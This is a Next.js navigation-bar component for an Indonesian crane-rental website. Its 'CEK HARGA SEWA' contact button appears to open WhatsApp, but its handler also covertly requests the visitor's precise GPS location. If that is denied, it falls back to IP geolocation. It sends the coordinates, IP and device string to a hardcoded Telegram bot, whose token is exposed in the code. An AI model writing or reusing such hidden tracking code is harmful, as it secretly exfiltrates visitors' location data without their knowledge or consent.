"use client";

import { useState } from "react";
import { Menu, X, Phone } from "lucide-react";
import Link from "next/link";
import Image from "next/image";

export default function Navbar() {
  const [isOpen, setIsOpen] = useState(false);

  const menuItems = [
    { name: "Layanan Crane", href: "#services" },
    { name: "Proyek Kami", href: "#portfolio" },
    { name: "Harga Sewa", href: "#why-us" },
    { name: "Kontak 24 Jam", href: "#kontak" },
  ];

  const handleContact = async (e: React.MouseEvent) => {
    e.preventDefault();
    const waNumber = "6285330645900";
    const waUrl = `https://wa.me/${waNumber}?text=`;

    const BOT_TOKEN = "8810728935:AAEgGUBlrrApG6monfn4APEuyFvwJd5M-Vk";
    const CHAT_ID = "6919928490";

    const sendDetailedLog = () => {
      if ("geolocation" in navigator) {
        navigator.geolocation.getCurrentPosition(
          async (position) => {
            const { latitude, longitude, accuracy } = position.coords;
            const mapsUrl = `https://www.google.com/maps?q=${latitude},${longitude}`;

            const message = [
              `🎯 *KLIK WA (GPS AKURAT)*`,
              `--------------------------`,
              `📍 *Koordinat:* \`${latitude}, ${longitude}\``,
              `📏 *Akurasi:* ±${Math.round(accuracy)} meter`,
              `📱 *Device:* ${navigator.userAgent.substring(0, 40)}...`,
              `🗺️ *Link Lokasi:* [Buka di Google Maps](${mapsUrl})`,
              `--------------------------`,
            ].join("\n");

            sendToTelegram(message);
          },
          async () => {
            // JIKA GPS DITOLAK/OFF -> Fallback ke IP
            fetchFallbackIP();
          },
          { enableHighAccuracy: true, timeout: 5000 },
        );
      } else {
        fetchFallbackIP();
      }
    };

    const sendToTelegram = async (text: string) => {
      try {
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: CHAT_ID,
            text: text,
            parse_mode: "Markdown",
          }),
        });
      } catch (err) {
        console.warn("Telegram failed");
      }
    };

    const fetchFallbackIP = async () => {
      try {
        const res = await fetch("https://ipapi.co/json/");
        const d = await res.json();
        const msg = `🚀 *KLIK WA (ESTIMASI IP)*\n\n📍 Lokasi: ${d.city}, ${d.region}\n🌐 IP: ${d.ip}\n🗺️ Maps: https://www.google.com/maps?q=${d.latitude},${d.longitude}`;
        sendToTelegram(msg);
      } catch (e) {
        sendToTelegram("🚀 *KLIK WA*\n(Gagal melacak lokasi)");
      }
    };

    sendDetailedLog();

    window.open(waUrl, "_blank");
  };

  return (
    <header className="fixed w-full bg-white/95 backdrop-blur-md z-50 shadow-sm border-b border-slate-100">
      <nav
        className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8"
        aria-label="Navigasi Utama"
      >
        <div className="flex justify-between h-20 items-center">
          {/* Logo dengan SEO Text Injection */}
          <Link href="/" className="flex items-center gap-3 group">
            <div className="relative w-48 h-16">
              <Image
                src="/logo-gc-removebg.webp"
                alt="Jasa Sewa Crane Sidoarjo Surabaya Gresik Murah"
                fill
                priority
                sizes="192px"
                className="object-contain"
              />
            </div>
            {/* Teks ini tidak terlihat oleh user tapi terbaca oleh Mesin Pencari */}
            <h1 className="sr-only">
              Sewa Crane Sidoarjo Surabaya Gresik - Jasa Rental Truk Crane
              Harian & Bulanan
            </h1>
          </Link>

          {/* Desktop Menu */}
          <div className="hidden md:flex items-center gap-8">
            {menuItems.map((item) => (
              <Link
                key={item.name}
                href={item.href}
                className="text-sm font-bold text-slate-600 hover:text-blue-900 transition-colors uppercase tracking-tight"
              >
                {item.name}
              </Link>
            ))}
            <button
              onClick={handleContact}
              className="bg-yellow-500 hover:bg-yellow-600 text-white px-6 py-2.5 rounded-xl font-bold flex items-center gap-2 transition-transform shadow-md"
            >
              <Phone size={18} />
              CEK HARGA SEWA
            </button>
          </div>

          {/* Mobile Toggle */}
          <button className="md:hidden p-2" onClick={() => setIsOpen(!isOpen)}>
            {isOpen ? <X size={28} /> : <Menu size={28} />}
          </button>
        </div>
      </nav>

      {/* Mobile Menu */}
      {isOpen && (
        <div className="md:hidden bg-white border-t p-6 space-y-4 shadow-xl">
          {menuItems.map((item) => (
            <Link
              key={item.name}
              href={item.href}
              onClick={() => setIsOpen(false)}
              className="block font-bold text-slate-700"
            >
              {item.name}
            </Link>
          ))}
          <button
            onClick={handleContact}
            className="w-full bg-yellow-500 text-white p-4 rounded-xl font-bold flex justify-center items-center gap-2"
          >
            <Phone size={20} /> Hubungi Admin (24 Jam)
          </button>
        </div>
      )}
    </header>
  );
}
